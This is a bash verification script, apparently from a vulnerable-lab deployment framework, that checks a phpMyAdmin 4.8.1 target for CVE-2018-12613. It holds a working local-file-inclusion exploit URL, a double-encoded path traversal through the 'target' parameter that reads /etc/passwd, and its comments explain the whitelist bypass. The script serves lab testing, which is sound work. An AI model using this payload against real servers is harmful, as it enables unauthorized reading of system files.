#!/usr/bin/env bash
#
# Ground-truth verification for the phpmyadmin_cve_2018_12613 native vuln role.
#
# CONVENTION (every deploy_native role ships one of these):
#   Usage:  verify.sh <target_host> [port]
#   Runs the role's ground-truth exploit against a deployed target and greps the
#   response for the vuln's success signal.
#   Exit 0 = exploit reproduced (PASS)   ·   Exit 1 = signal not found (FAIL)
#   Prints one PASS/FAIL summary line (parseable) + evidence.
#
# This vuln: phpMyAdmin 4.8.1 LFI via the index.php `target` parameter (CVE-2018-12613).
# The %253f double-encodes `?` so Core::checkPageValidity's whitelist passes but the
# include still resolves the path traversal. Signal: `root:x:0:0` (from /etc/passwd).
set -uo pipefail

ROLE="phpmyadmin_cve_2018_12613"
HOST="${1:?usage: verify.sh <target_host> [port]}"
PORT="${2:-8080}"
SIGNAL='root:x:0:0'

URL="http://${HOST}:${PORT}/index.php?target=db_sql.php%253f/../../../../../../../../etc/passwd"
OUT="$(curl -s --max-time 20 "$URL" 2>/dev/null)"

if grep -q "$SIGNAL" <<<"$OUT"; then
  echo "PASS  ${ROLE}  ${HOST}:${PORT}  (signal: ${SIGNAL})"
  grep -o 'root:x:0:0:[^ <]*' <<<"$OUT" | head -1
  exit 0
else
  echo "FAIL  ${ROLE}  ${HOST}:${PORT}  (signal '${SIGNAL}' not found)"
  echo "---- response (first 300 chars) ----"
  printf '%s\n' "${OUT:0:300}"
  exit 1
fi
